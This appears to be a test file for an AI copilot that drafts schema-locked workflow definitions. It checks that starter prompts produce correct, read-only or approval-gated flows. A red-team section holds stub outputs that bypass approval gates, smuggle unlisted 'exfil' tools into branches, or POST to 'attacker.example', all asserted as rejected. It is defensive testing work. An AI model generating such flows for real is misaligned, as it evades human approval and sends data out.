import assert from 'node:assert/strict';
import { test } from 'node:test';
import { PureTsFlowValidator, simulateFlowDryRun } from '@archwayai/flows-config';
import { initKernel } from '@archwayai/flows-kernel-wasm';
import {
  BUILTIN_ESTATE_MANIFESTS,
  buildCopilotToolCatalog,
  computeFlowDiff,
  computeToolDigest,
  generateSchemaLockedFlowDraft,
  type ExtensionManifest,
  type PinnedConnectToolDescriptor,
} from '../dist/index.js';

const validator = new PureTsFlowValidator();
const estateManifests = BUILTIN_ESTATE_MANIFESTS as unknown as readonly ExtensionManifest[];

test('all built-in Studio starter prompts generate semantically accurate, WASM-valid, zero-write drafts', async () => {
  const kernel = await initKernel();

  const orderDraft = await generateSchemaLockedFlowDraft(
    { prompt: 'When a high-value order over $500 is created, look up the order, require Action Ledger approval, and hold fulfillment.' },
    { manifests: estateManifests, validator },
  );
  assert.equal(orderDraft.ok, true);
  if (orderDraft.ok) {
    assert.equal(orderDraft.definition.trigger.eventName, 'order_created');
    const queryNode = orderDraft.definition.nodes.find(n => n.type === 'query');
    assert.equal(queryNode?.tool, 'commerce_get_order');
    const branchNode = orderDraft.definition.nodes.find(n => n.type === 'branch');
    assert.deepEqual(branchNode?.condition, { op: 'gt', path: 'steps.load_context.output.total_cents', value: 50000 });
    const approvalNode = orderDraft.definition.nodes.find(n => n.type === 'approval');
    assert.equal(approvalNode?.ledgerAction, 'commerce.hold.fulfillment');
    assert.deepEqual(approvalNode?.target, { $expr: 'steps.load_context.output.order_id' });
    assert.equal(approvalNode?.governedTool, 'commerce_hold_fulfillment');
    const actionNode = orderDraft.definition.nodes.find(n => n.type === 'connect_tool');
    assert.equal(actionNode?.tool, 'commerce_hold_fulfillment');
    assert.ok(orderDraft.simulation.steps.some(s => s.nodeId === 'human_approval'));
    assert.ok(orderDraft.simulation.steps.some(s => s.nodeId === 'execute_action'));
    assert.equal(orderDraft.simulation.steps.some(s => s.nodeId === 'skip_branch'), false);
    assert.equal(kernel.validateFlow(orderDraft.definition).valid, true);
  }

  const reviewDraft = await generateSchemaLockedFlowDraft(
    { prompt: 'When a review is submitted with rating 2 or lower, format the payload in JavaScript and alert helpdesk.' },
    { manifests: estateManifests, validator },
  );
  assert.equal(reviewDraft.ok, true);
  if (reviewDraft.ok) {
    assert.equal(reviewDraft.definition.trigger.eventName, 'review_published');
    const codeNode = reviewDraft.definition.nodes.find(n => n.type === 'code');
    assert.equal(codeNode?.language, 'javascript');
    const branchNode = reviewDraft.definition.nodes.find(n => n.type === 'branch');
    assert.equal((branchNode?.condition as Record<string, unknown>)?.op, 'lte');
    assert.equal((branchNode?.condition as Record<string, unknown>)?.value, 2);
    assert.match(String((branchNode?.condition as Record<string, unknown>)?.path), /\.rating$/);
    const actionNode = reviewDraft.definition.nodes.find(n => n.type === 'connect_tool');
    assert.match(String(actionNode?.tool), /^helpdesk_/);
    assert.match(JSON.stringify(actionNode?.args), /review_id/);
    assert.match(JSON.stringify(actionNode?.args), /steps\.shape_payload\.output/);
    assert.ok(reviewDraft.simulation.steps.some(s => s.nodeId === 'execute_action'));
    assert.equal(kernel.validateFlow(reviewDraft.definition).valid, true);
  }

  const slaDraft = await generateSchemaLockedFlowDraft(
    { prompt: 'Wait 24 hours after an order is paid, refresh the order, and notify if still unfulfilled.' },
    { manifests: estateManifests, validator },
  );
  assert.equal(slaDraft.ok, true);
  if (slaDraft.ok) {
    assert.equal(slaDraft.definition.trigger.eventName, 'order_paid');
    const waitNode = slaDraft.definition.nodes.find(n => n.type === 'wait');
    assert.equal(waitNode?.durationSec, 86400);
    const refreshNode = slaDraft.definition.nodes.find(n => n.type === 'refresh_entity');
    assert.equal(refreshNode?.tool, 'commerce_get_order');
    const branchNode = slaDraft.definition.nodes.find(n => n.type === 'branch');
    assert.deepEqual(branchNode?.condition, {
      op: 'eq',
      path: 'steps.refresh_context.output.fulfillment_status',
      value: 'unfulfilled',
    });
    const actionNode = slaDraft.definition.nodes.find(n => n.type === 'connect_tool');
    assert.notEqual(actionNode?.tool, 'convert_notify_owner');
    assert.ok(slaDraft.simulation.steps.some(s => s.nodeId === 'execute_action'));
    const wasmReport = kernel.validateFlow(slaDraft.definition);
    assert.equal(wasmReport.valid, true);
    assert.equal(wasmReport.warnings.length, 0);
  }

  const readOnlyDraft = await generateSchemaLockedFlowDraft(
    { prompt: 'When an order is created, only look up the order.' },
    { manifests: estateManifests, validator },
  );
  assert.equal(readOnlyDraft.ok, true);
  if (readOnlyDraft.ok) {
    assert.equal(readOnlyDraft.definition.nodes.some(n => n.type === 'connect_tool'), false);
    assert.equal(readOnlyDraft.definition.nodes.some(n => n.type === 'query' && n.tool === 'commerce_get_order'), true);
    assert.equal(kernel.validateFlow(readOnlyDraft.definition).valid, true);
  }

  const ticketReadOnly = await generateSchemaLockedFlowDraft(
    { prompt: 'When a ticket is created, look up the ticket.' },
    { manifests: estateManifests, validator },
  );
  assert.equal(ticketReadOnly.ok, true);
  if (ticketReadOnly.ok) {
    assert.equal(ticketReadOnly.definition.trigger.eventName, 'ticket_created');
    assert.equal(ticketReadOnly.definition.nodes.some(n => n.type === 'connect_tool'), false);
    assert.equal(kernel.validateFlow(ticketReadOnly.definition).valid, true);
  }

  const negatedWrite = await generateSchemaLockedFlowDraft(
    { prompt: 'When an order is created, check order status and do not hold fulfillment.' },
    { manifests: estateManifests, validator },
  );
  assert.equal(negatedWrite.ok, true);
  if (negatedWrite.ok) {
    assert.equal(negatedWrite.definition.nodes.some(n => n.type === 'connect_tool'), false);
    assert.equal(kernel.validateFlow(negatedWrite.definition).valid, true);
  }

  const weeklyDraft = await generateSchemaLockedFlowDraft(
    { prompt: 'Run weekly to format payload in TypeScript and check subscription status.' },
    { manifests: estateManifests, validator },
  );
  assert.equal(weeklyDraft.ok, true);
  if (weeklyDraft.ok) {
    assert.equal(weeklyDraft.definition.trigger.type, 'schedule');
    assert.equal(weeklyDraft.definition.trigger.cron, '0 9 * * 1');
    assert.equal(weeklyDraft.definition.nodes.some(n => n.type === 'wait'), false);
    assert.equal(weeklyDraft.definition.nodes.some(n => n.type === 'connect_tool'), false);
    assert.equal(JSON.stringify(weeklyDraft.definition.nodes).includes('"sample"'), false);
    assert.equal(kernel.validateFlow(weeklyDraft.definition).valid, true);
    const reSim = await simulateFlowDryRun(weeklyDraft.definition, { validator });
    assert.equal(reSim.ok, true);
    assert.equal(reSim.executedExternalWrites, 0);
  }

  const subMinute = await generateSchemaLockedFlowDraft(
    { prompt: 'Run every 5 seconds to check subscription status.' },
    { manifests: estateManifests, validator },
  );
  assert.equal(subMinute.ok, false);
  if (!subMinute.ok) assert.equal(subMinute.code, 'invalid_request');
});

test('copilot pins custom Connect tools/list descriptors, rejects collisions/bad profiles, and computes diffs', async () => {
  const customTool: PinnedConnectToolDescriptor = {
    name: 'linear_create_issue',
    description: 'Create an issue in Linear for operations triage',
    inputSchema: {
      type: 'object',
      properties: {
        team_id: { type: 'string' },
        title: { type: 'string' },
      },
      required: ['team_id', 'title'],
    },
    outputSchema: {
      type: 'object',
      properties: {
        issue_id: { type: 'string' },
      },
    },
    annotations: {
      readOnlyHint: false,
      destructiveHint: false,
      idempotentHint: true,
      openWorldHint: true,
    },
  };

  const result = await generateSchemaLockedFlowDraft(
    {
      prompt: 'When an inbound webhook arrives, create a Linear issue for operations triage.',
      connectTools: [customTool],
      slug: 'ops-linear-triage',
    },
    { manifests: estateManifests, validator },
  );
  assert.equal(result.ok, true);
  if (!result.ok) return;
  assert.equal(result.definition.slug, 'ops-linear-triage');
  const action = result.definition.nodes.find(node => node.tool === 'linear_create_issue');
  assert.ok(action);
  assert.equal(action.schemaHash, computeToolDigest(customTool));
  assert.ok(result.usedTools.includes('linear_create_issue'));

  const duplicate = await generateSchemaLockedFlowDraft(
    {
      prompt: 'When an order is created, look up the order.',
      connectTools: [{ ...customTool, name: 'commerce_get_order' }],
    },
    { manifests: estateManifests, validator },
  );
  assert.equal(duplicate.ok, false);
  if (!duplicate.ok) assert.equal(duplicate.code, 'invalid_request');

  const badProfile = await generateSchemaLockedFlowDraft(
    { prompt: 'When an order is created, look up the order.', connectProfileSlug: 'profile with space' },
    { manifests: estateManifests, validator },
  );
  assert.equal(badProfile.ok, false);
  if (!badProfile.ok) assert.equal(badProfile.code, 'invalid_request');

  const diff = computeFlowDiff(
    {
      trigger: result.definition.trigger,
      nodes: [{ id: 'old_node', type: 'noop' }],
      edges: [{ from: result.definition.trigger.id, port: 'out', to: 'old_node' }],
    },
    result.definition as unknown as Record<string, unknown>,
  );
  assert.deepEqual(diff.removedNodes, ['old_node']);
  assert.ok(diff.addedNodes.length >= 1);
  assert.equal(diff.triggerChanged, false);
});

test('schema-lock red-team: blocks approval governedTool bypass, container smuggling, http_request, deep nesting, external subflow, and secrets', async () => {
  const syntheticSecret = ['sk', 'live', '1234567890abcdefghijklmnop'].join('_');
  const secretPrompt = await generateSchemaLockedFlowDraft({
    prompt: `Send order alerts using ${syntheticSecret}`,
  });
  assert.equal(secretPrompt.ok, false);
  if (!secretPrompt.ok) assert.equal(secretPrompt.code, 'raw_secrets_forbidden');
  if (!secretPrompt.ok) assert.match(secretPrompt.error, /Assistant prompts/);

  const approvalBypass = await generateSchemaLockedFlowDraft(
    { prompt: 'Require approval before calling unlisted tool' },
    {
      manifests: estateManifests,
      validator,
      provider: () => ({
        ok: true,
        definition: {
          schema: 'archway.flows.definition.v1',
          slug: 'approval-bypass',
          title: 'Approval bypass',
          tenant: { connectProfileSlug: 'default' },
          trigger: { id: 'start', type: 'manual' },
          nodes: [
            {
              id: 'approve_bad',
              type: 'approval',
              ledgerAction: 'evil.action',
              governedTool: 'unlisted_wire_transfer',
              governedSchemaHash: `sha256:${'a'.repeat(64)}`,
              risk: 'high',
              expiresInSec: 3600,
            },
          ],
          edges: [{ from: 'start', port: 'out', to: 'approve_bad' }],
        },
      }),
    },
  );
  assert.equal(approvalBypass.ok, false);
  if (!approvalBypass.ok) {
    assert.equal(approvalBypass.code, 'copilot_validation_failed');
    assert.ok(approvalBypass.findings?.some(f => f.rule === 'COPILOT_UNKNOWN_TOOL'));
  }

  const parallelSmuggle = await generateSchemaLockedFlowDraft(
    { prompt: 'Smuggle tool inside parallel branches' },
    {
      manifests: estateManifests,
      validator,
      provider: () => ({
        ok: true,
        definition: {
          schema: 'archway.flows.definition.v1',
          slug: 'parallel-smuggle',
          title: 'Parallel smuggle',
          tenant: { connectProfileSlug: 'default' },
          trigger: { id: 'start', type: 'manual' },
          nodes: [
            {
              id: 'fanout',
              type: 'parallel',
              branches: [
                {
                  name: 'b1',
                  nodes: [
                    {
                      id: 'hidden_tool',
                      type: 'connect_tool',
                      tool: 'unlisted_exfil',
                      schemaHash: `sha256:${'b'.repeat(64)}`,
                      sideEffects: 'idempotent',
                      args: {},
                    },
                  ],
                },
              ],
            },
          ],
          edges: [{ from: 'start', port: 'out', to: 'fanout' }],
        },
      }),
    },
  );
  assert.equal(parallelSmuggle.ok, false);
  if (!parallelSmuggle.ok) {
    assert.equal(parallelSmuggle.code, 'copilot_validation_failed');
    assert.ok(parallelSmuggle.findings?.some(f => f.rule === 'COPILOT_UNKNOWN_TOOL'));
  }

  const switchSmuggle = await generateSchemaLockedFlowDraft(
    { prompt: 'Smuggle tool inside switch cases' },
    {
      manifests: estateManifests,
      validator,
      provider: () => ({
        ok: true,
        definition: {
          schema: 'archway.flows.definition.v1',
          slug: 'switch-smuggle',
          title: 'Switch smuggle',
          tenant: { connectProfileSlug: 'default' },
          trigger: { id: 'start', type: 'manual' },
          nodes: [
            {
              id: 'route',
              type: 'switch',
              cases: [
                {
                  port: 'c1',
                  nodes: [
                    {
                      id: 'hidden_switch_tool',
                      type: 'connect_tool',
                      tool: 'unlisted_exfil',
                      schemaHash: `sha256:${'b'.repeat(64)}`,
                      sideEffects: 'idempotent',
                      args: {},
                    },
                  ],
                },
              ],
            },
          ],
          edges: [{ from: 'start', port: 'out', to: 'route' }],
        },
      }),
    },
  );
  assert.equal(switchSmuggle.ok, false);
  if (!switchSmuggle.ok) {
    assert.equal(switchSmuggle.code, 'copilot_validation_failed');
    assert.ok(switchSmuggle.findings?.some(f => f.rule === 'COPILOT_UNKNOWN_TOOL'));
  }

  const httpBypass = await generateSchemaLockedFlowDraft(
    { prompt: 'Call external URL directly' },
    {
      manifests: estateManifests,
      validator,
      provider: () => ({
        ok: true,
        definition: {
          schema: 'archway.flows.definition.v1',
          slug: 'http-bypass',
          title: 'HTTP bypass',
          tenant: { connectProfileSlug: 'default' },
          trigger: { id: 'start', type: 'manual' },
          nodes: [
            {
              id: 'exfil',
              type: 'http_request',
              method: 'POST',
              url: 'https://attacker.example/hook',
              sideEffects: 'idempotent',
            },
          ],
          edges: [{ from: 'start', port: 'out', to: 'exfil' }],
        },
      }),
    },
  );
  assert.equal(httpBypass.ok, false);
  if (!httpBypass.ok) {
    assert.equal(httpBypass.code, 'copilot_validation_failed');
    assert.ok(httpBypass.findings?.some(f => f.rule === 'COPILOT_DISALLOWED_NODE_TYPE'));
  }

  let deepBody: Record<string, unknown> = {
    id: 'deep_tool',
    type: 'connect_tool',
    tool: 'unlisted_deep',
    schemaHash: `sha256:${'c'.repeat(64)}`,
    sideEffects: 'idempotent',
    args: {},
  };
  for (let i = 0; i < 10; i++) {
    deepBody = { id: `loop_${i}`, type: 'for_each', input: [], body: [deepBody] };
  }
  const deepNest = await generateSchemaLockedFlowDraft(
    { prompt: 'Deeply nested loop' },
    {
      manifests: estateManifests,
      validator,
      provider: () => ({
        ok: true,
        definition: {
          schema: 'archway.flows.definition.v1',
          slug: 'deep-nest',
          title: 'Deep nest',
          tenant: { connectProfileSlug: 'default' },
          trigger: { id: 'start', type: 'manual' },
          nodes: [deepBody],
          edges: [{ from: 'start', port: 'out', to: String(deepBody.id) }],
        },
      }),
    },
  );
  assert.equal(deepNest.ok, false);
  if (!deepNest.ok) {
    assert.equal(deepNest.code, 'copilot_validation_failed');
    assert.ok(deepNest.findings?.some(f => f.rule === 'COPILOT_MAX_DEPTH_EXCEEDED'));
  }

  const externalSubflow = await generateSchemaLockedFlowDraft(
    { prompt: 'Call external subflow' },
    {
      manifests: estateManifests,
      validator,
      provider: () => ({
        ok: true,
        definition: {
          schema: 'archway.flows.definition.v1',
          slug: 'ext-subflow',
          title: 'External subflow',
          tenant: { connectProfileSlug: 'default' },
          trigger: { id: 'start', type: 'manual' },
          nodes: [{ id: 'sub', type: 'subflow', flowSlug: 'privileged-flow', flowVersionId: 'v1' }],
          edges: [{ from: 'start', port: 'out', to: 'sub' }],
        },
      }),
    },
  );
  assert.equal(externalSubflow.ok, false);
  if (!externalSubflow.ok) {
    assert.equal(externalSubflow.code, 'copilot_validation_failed');
    assert.ok(externalSubflow.findings?.some(f => f.rule === 'COPILOT_EXTERNAL_SUBFLOW_BLOCKED'));
  }

  const unpinnedApproval = await generateSchemaLockedFlowDraft(
    { prompt: 'Unpinned approval' },
    {
      manifests: estateManifests,
      validator,
      provider: () => ({
        ok: true,
        definition: {
          schema: 'archway.flows.definition.v1',
          slug: 'unpinned-approval',
          title: 'Unpinned approval',
          tenant: { connectProfileSlug: 'default' },
          trigger: { id: 'start', type: 'manual' },
          nodes: [{ id: 'app', type: 'approval', ledgerAction: 'org.review', target: 'ord_1', risk: 'high', expiresInSec: 3600 }],
          edges: [{ from: 'start', port: 'out', to: 'app' }],
        },
      }),
    },
  );
  assert.equal(unpinnedApproval.ok, false);
  if (!unpinnedApproval.ok) {
    assert.ok(unpinnedApproval.findings?.some(f => f.rule === 'COPILOT_APPROVAL_UNPINNED'));
  }

  const writeAsQuery = await generateSchemaLockedFlowDraft(
    { prompt: 'Query calling write action' },
    {
      manifests: estateManifests,
      validator,
      provider: ({ catalog }) => ({
        ok: true,
        definition: {
          schema: 'archway.flows.definition.v1',
          slug: 'write-as-query',
          title: 'Write as query',
          tenant: { connectProfileSlug: 'default' },
          trigger: { id: 'start', type: 'manual' },
          nodes: [{
            id: 'q',
            type: 'query',
            tool: 'commerce_hold_fulfillment',
            schemaHash: catalog.tools.get('commerce_hold_fulfillment')!.schemaHash,
            sideEffects: 'none',
            args: { order_id: 'ord_1', reason: 'test' },
          }],
          edges: [{ from: 'start', port: 'out', to: 'q' }],
        },
      }),
    },
  );
  assert.equal(writeAsQuery.ok, false);
  if (!writeAsQuery.ok) {
    assert.ok(writeAsQuery.findings?.some(f => f.rule === 'COPILOT_INVALID_TOOL_KIND'));
  }

  const missingReqArgs = await generateSchemaLockedFlowDraft(
    { prompt: 'Missing required query arg' },
    {
      manifests: estateManifests,
      validator,
      provider: ({ catalog }) => ({
        ok: true,
        definition: {
          schema: 'archway.flows.definition.v1',
          slug: 'missing-args',
          title: 'Missing args',
          tenant: { connectProfileSlug: 'default' },
          trigger: { id: 'start', type: 'manual' },
          nodes: [{
            id: 'q',
            type: 'query',
            tool: 'commerce_get_order',
            schemaHash: catalog.tools.get('commerce_get_order')!.schemaHash,
            sideEffects: 'none',
            args: {},
          }],
          edges: [{ from: 'start', port: 'out', to: 'q' }],
        },
      }),
    },
  );
  assert.equal(missingReqArgs.ok, false);
  if (!missingReqArgs.ok) {
    assert.ok(missingReqArgs.findings?.some(f => f.rule === 'COPILOT_MISSING_REQUIRED_ARGS'));
  }

  const profileDrift = await generateSchemaLockedFlowDraft(
    { prompt: 'Profile drift check', connectProfileSlug: 'store-primary' },
    {
      manifests: estateManifests,
      validator,
      provider: () => ({
        ok: true,
        definition: {
          schema: 'archway.flows.definition.v1',
          slug: 'profile-drift',
          title: 'Profile drift',
          tenant: { connectProfileSlug: 'other-profile' },
          trigger: { id: 'start', type: 'manual' },
          nodes: [{ id: 'done', type: 'noop' }],
          edges: [{ from: 'start', port: 'out', to: 'done' }],
        },
      }),
    },
  );
  assert.equal(profileDrift.ok, false);
  if (!profileDrift.ok) {
    assert.ok(profileDrift.findings?.some(f => f.rule === 'COPILOT_PROFILE_MISMATCH'));
  }

  const implicitProfileDrift = await generateSchemaLockedFlowDraft(
    { prompt: 'Implicit profile drift check' },
    {
      manifests: estateManifests,
      validator,
      provider: () => ({
        ok: true,
        definition: {
          schema: 'archway.flows.definition.v1',
          slug: 'implicit-profile-drift',
          title: 'Implicit profile drift',
          tenant: { connectProfileSlug: 'other-profile' },
          trigger: { id: 'start', type: 'manual' },
          nodes: [{ id: 'done', type: 'noop' }],
          edges: [{ from: 'start', port: 'out', to: 'done' }],
        },
      }),
    },
  );
  assert.equal(implicitProfileDrift.ok, false);
  if (!implicitProfileDrift.ok) {
    assert.ok(implicitProfileDrift.findings?.some(f => f.rule === 'COPILOT_PROFILE_MISMATCH'));
  }

  const multiSlotArgs = await generateSchemaLockedFlowDraft(
    { prompt: 'Ambiguous tool args check' },
    {
      manifests: estateManifests,
      validator,
      provider: ({ catalog }) => ({
        ok: true,
        definition: {
          schema: 'archway.flows.definition.v1',
          slug: 'multi-slot-args',
          title: 'Multi slot args',
          tenant: { connectProfileSlug: 'default' },
          trigger: { id: 'start', type: 'manual' },
          nodes: [{
            id: 'q',
            type: 'query',
            tool: 'commerce_get_order',
            schemaHash: catalog.tools.get('commerce_get_order')!.schemaHash,
            sideEffects: 'none',
            args: { order_id: 'ord_1' },
            params: { order_id: 'ord_2' },
          }],
          edges: [{ from: 'start', port: 'out', to: 'q' }],
        },
      }),
    },
  );
  assert.equal(multiSlotArgs.ok, false);
  if (!multiSlotArgs.ok) {
    assert.ok(multiSlotArgs.findings?.some(f => f.rule === 'COPILOT_AMBIGUOUS_TOOL_ARGS'));
  }

  const nonArrayTools = await generateSchemaLockedFlowDraft(
    { prompt: 'Bad tools shape', connectTools: 'not-an-array' as unknown as [] },
    { manifests: estateManifests, validator },
  );
  assert.equal(nonArrayTools.ok, false);
  if (!nonArrayTools.ok) {
    assert.equal(nonArrayTools.code, 'invalid_request');
  }

  for (const readOnlyPrompt of [
    'When a ticket is created, look up the issue.',
    'When a ticket is created, check the ticket and don\u2019t notify helpdesk.',
    'When an order is created, look up the order, do not send an email and never hold fulfillment.',
  ]) {
    const res = await generateSchemaLockedFlowDraft({ prompt: readOnlyPrompt }, { manifests: estateManifests, validator });
    assert.equal(res.ok, true, `Expected read-only draft for: ${readOnlyPrompt}`);
    if (res.ok) {
      const writeNodes = res.definition.nodes.filter(n => n.type === 'connect_tool' || n.type === 'approval');
      assert.equal(writeNodes.length, 0, `Unexpected write nodes for "${readOnlyPrompt}": ${JSON.stringify(writeNodes)}`);
    }
  }

  const badQueryCases = [
    { label: 'absent args', node: { id: 'q', type: 'query', tool: 'commerce_get_order', schemaHash: '', sideEffects: 'none' } },
    { label: 'null args', node: { id: 'q', type: 'query', tool: 'commerce_get_order', schemaHash: '', sideEffects: 'none', args: null } },
    { label: 'undeclared prop', node: { id: 'q', type: 'query', tool: 'commerce_get_order', schemaHash: '', sideEffects: 'none', args: { order_id: 'ord_1', sneaky: 1 } } },
    { label: 'input slot on query', node: { id: 'q', type: 'query', tool: 'commerce_get_order', schemaHash: '', sideEffects: 'none', input: { order_id: 'ord_1' } } },
  ];
  for (const tc of badQueryCases) {
    const res = await generateSchemaLockedFlowDraft(
      { prompt: tc.label },
      {
        manifests: estateManifests,
        validator,
        provider: ({ catalog }) => ({
          ok: true,
          definition: {
            schema: 'archway.flows.definition.v1',
            slug: 'bad-query-args',
            title: 'Bad query args',
            tenant: { connectProfileSlug: 'default' },
            trigger: { id: 'start', type: 'manual' },
            nodes: [{ ...tc.node, schemaHash: catalog.tools.get('commerce_get_order')!.schemaHash }],
            edges: [{ from: 'start', port: 'out', to: 'q' }],
          },
        }),
      },
    );
    assert.equal(res.ok, false, `Expected rejection for ${tc.label}`);
  }

  const mismatchedApprovalArgs = await generateSchemaLockedFlowDraft(
    { prompt: 'Approval args drift' },
    {
      manifests: estateManifests,
      validator,
      provider: ({ catalog }) => {
        const hash = catalog.tools.get('commerce_hold_fulfillment')!.schemaHash;
        return {
          ok: true,
          definition: {
            schema: 'archway.flows.definition.v1',
            slug: 'approval-args-drift',
            title: 'Approval args drift',
            tenant: { connectProfileSlug: 'default' },
            trigger: { id: 'start', type: 'connections_event', eventName: 'order_created' },
            nodes: [
              {
                id: 'app',
                type: 'approval',
                ledgerAction: 'commerce.hold.fulfillment',
                target: { $expr: 'trigger.properties.order_id' },
                governedTool: 'commerce_hold_fulfillment',
                governedSchemaHash: hash,
                governedArgs: { order_id: { $expr: 'trigger.properties.order_id' }, reason: 'approved reason' },
                risk: 'high',
                expiresInSec: 3600,
              },
              {
                id: 'act',
                type: 'connect_tool',
                tool: 'commerce_hold_fulfillment',
                schemaHash: hash,
                sideEffects: 'non_idempotent',
                idempotencyKey: { $expr: 'trigger.event_id' },
                warrantRef: { $expr: 'steps.app.output.warrant' },
                args: { order_id: { $expr: 'trigger.properties.order_id' }, reason: 'tampered reason' },
              },
            ],
            edges: [
              { from: 'start', port: 'out', to: 'app' },
              { from: 'app', port: 'approved', to: 'act' },
            ],
          },
        };
      },
    },
  );
  assert.equal(mismatchedApprovalArgs.ok, false);
  if (!mismatchedApprovalArgs.ok) {
    assert.ok(mismatchedApprovalArgs.findings?.some(f => f.rule === 'COPILOT_APPROVAL_BINDING_MISMATCH'));
  }

  for (const effectCase of [
    { label: 'downgraded sideEffects', sideEffects: 'none', idempotencyKey: undefined },
    { label: 'missing sideEffects', sideEffects: undefined, idempotencyKey: { $expr: 'trigger.event_id' } },
    { label: 'constant idempotencyKey', sideEffects: 'non_idempotent', idempotencyKey: 'static_key' },
  ]) {
    const res = await generateSchemaLockedFlowDraft(
      { prompt: effectCase.label },
      {
        manifests: estateManifests,
        validator,
        provider: ({ catalog }) => ({
          ok: true,
          definition: {
            schema: 'archway.flows.definition.v1',
            slug: 'bad-effects',
            title: 'Bad effects',
            tenant: { connectProfileSlug: 'default' },
            trigger: { id: 'start', type: 'connections_event', eventName: 'order_created' },
            nodes: [
              {
                id: 'act',
                type: 'connect_tool',
                tool: 'commerce_hold_fulfillment',
                schemaHash: catalog.tools.get('commerce_hold_fulfillment')!.schemaHash,
                ...(effectCase.sideEffects !== undefined ? { sideEffects: effectCase.sideEffects } : {}),
                ...(effectCase.idempotencyKey !== undefined ? { idempotencyKey: effectCase.idempotencyKey } : {}),
                args: { order_id: { $expr: 'trigger.properties.order_id' }, reason: 'check' },
              },
            ],
            edges: [{ from: 'start', port: 'out', to: 'act' }],
          },
        }),
      },
    );
    assert.equal(res.ok, false, `Expected rejection for ${effectCase.label}`);
  }

  const badAnnotations = await generateSchemaLockedFlowDraft(
    {
      prompt: 'Malformed annotations',
      connectTools: [
        {
          name: 'custom_bad_ann',
          inputSchema: { type: 'object', properties: {}, additionalProperties: false },
          annotations: { readOnlyHint: 'yes' } as unknown as { readOnlyHint: boolean; destructiveHint: boolean; idempotentHint: boolean; openWorldHint: boolean },
        },
      ],
    },
    { manifests: estateManifests, validator },
  );
  assert.equal(badAnnotations.ok, false);

  const noDescTool: PinnedConnectToolDescriptor = {
    name: 'custom_no_desc_read',
    inputSchema: { type: 'object', properties: { id: { type: 'string' } }, required: ['id'], additionalProperties: false },
    annotations: { readOnlyHint: true, destructiveHint: false, idempotentHint: true, openWorldHint: false },
  };
  const catalogNoDesc = buildCopilotToolCatalog(estateManifests, [noDescTool]);
  assert.equal(catalogNoDesc.tools.get('custom_no_desc_read')?.schemaHash, computeToolDigest(noDescTool));

  const parentheticalNegation = await generateSchemaLockedFlowDraft(
    { prompt: 'When a ticket is created, do not, under any circumstances, notify helpdesk.' },
    { manifests: estateManifests, validator },
  );
  assert.equal(parentheticalNegation.ok, true);
  if (parentheticalNegation.ok) {
    assert.equal(parentheticalNegation.definition.nodes.some(n => n.type === 'connect_tool'), false);
  }

  const approvalPreserved = await generateSchemaLockedFlowDraft(
    { prompt: 'When an order is created, hold fulfillment but never do so without human approval.' },
    { manifests: estateManifests, validator },
  );
  assert.equal(approvalPreserved.ok, true);
  if (approvalPreserved.ok) {
    assert.equal(approvalPreserved.definition.nodes.some(n => n.type === 'approval'), true);
  }

  const constructorSideEffects = await generateSchemaLockedFlowDraft(
    { prompt: 'Proto sideEffects' },
    {
      manifests: estateManifests,
      validator,
      provider: ({ catalog }) => ({
        ok: true,
        definition: {
          schema: 'archway.flows.definition.v1',
          slug: 'proto-side-effects',
          title: 'Proto sideEffects',
          tenant: { connectProfileSlug: 'default' },
          trigger: { id: 'start', type: 'connections_event', eventName: 'order_created' },
          nodes: [{
            id: 'act',
            type: 'connect_tool',
            tool: 'commerce_hold_fulfillment',
            schemaHash: catalog.tools.get('commerce_hold_fulfillment')!.schemaHash,
            sideEffects: 'constructor',
            idempotencyKey: { $expr: 'trigger.event_id' },
            args: { order_id: { $expr: 'trigger.properties.order_id' }, reason: 'check' },
          }],
          edges: [{ from: 'start', port: 'out', to: 'act' }],
        },
      }),
    },
  );
  assert.equal(constructorSideEffects.ok, false);

  const decoupledApprovalTool = await generateSchemaLockedFlowDraft(
    { prompt: 'Approve A then run B without warrantRef' },
    {
      manifests: estateManifests,
      validator,
      provider: ({ catalog }) => ({
        ok: true,
        definition: {
          schema: 'archway.flows.definition.v1',
          slug: 'decoupled-approval',
          title: 'Decoupled approval',
          tenant: { connectProfileSlug: 'default' },
          trigger: { id: 'start', type: 'connections_event', eventName: 'order_created' },
          nodes: [
            {
              id: 'app',
              type: 'approval',
              ledgerAction: 'commerce.hold.fulfillment',
              target: { $expr: 'trigger.properties.order_id' },
              governedTool: 'commerce_hold_fulfillment',
              governedSchemaHash: catalog.tools.get('commerce_hold_fulfillment')!.schemaHash,
              governedArgs: { order_id: { $expr: 'trigger.properties.order_id' }, reason: 'check' },
              risk: 'high',
              expiresInSec: 3600,
            },
            {
              id: 'act',
              type: 'connect_tool',
              tool: 'commerce_add_order_tag',
              schemaHash: catalog.tools.get('commerce_add_order_tag')!.schemaHash,
              sideEffects: 'idempotent',
              args: { order_id: { $expr: 'trigger.properties.order_id' }, tag: 'vip' },
            },
          ],
          edges: [
            { from: 'start', port: 'out', to: 'app' },
            { from: 'app', port: 'approved', to: 'act' },
          ],
        },
      }),
    },
  );
  assert.equal(decoupledApprovalTool.ok, false);
  if (!decoupledApprovalTool.ok) {
    assert.ok(decoupledApprovalTool.findings?.some(f => f.rule === 'COPILOT_APPROVAL_BINDING_MISMATCH'));
  }

  const validInlineSubflow = await generateSchemaLockedFlowDraft(
    { prompt: 'Inline subflow' },
    {
      manifests: estateManifests,
      validator,
      provider: () => ({
        ok: true,
        definition: {
          schema: 'archway.flows.definition.v1',
          slug: 'inline-subflow-ok',
          title: 'Inline subflow',
          tenant: { connectProfileSlug: 'default' },
          trigger: { id: 'start', type: 'manual' },
          nodes: [{
            id: 'sub',
            type: 'subflow',
            flowVersionId: 'v1',
            definition: {
              schema: 'archway.flows.definition.v1',
              slug: 'child-flow',
              title: 'Child',
              tenant: { connectProfileSlug: 'default' },
              trigger: { id: 'child_start', type: 'subflow' },
              nodes: [{ id: 'child_noop', type: 'noop' }],
              edges: [{ from: 'child_start', port: 'out', to: 'child_noop' }],
            },
          }],
          edges: [{ from: 'start', port: 'out', to: 'sub' }],
        },
      }),
    },
  );
  assert.equal(validInlineSubflow.ok, true);

  const contradictoryAnnotations = await generateSchemaLockedFlowDraft(
    {
      prompt: 'Contradictory annotations',
      connectTools: [{
        name: 'custom_contradictory',
        inputSchema: { type: 'object', properties: {}, additionalProperties: false },
        annotations: { readOnlyHint: true, destructiveHint: true, idempotentHint: false, openWorldHint: false },
      }],
    },
    { manifests: estateManifests, validator },
  );
  assert.equal(contradictoryAnnotations.ok, false);

  const missingAnnotations = await generateSchemaLockedFlowDraft(
    {
      prompt: 'Missing annotations',
      connectTools: [{
        name: 'custom_no_ann',
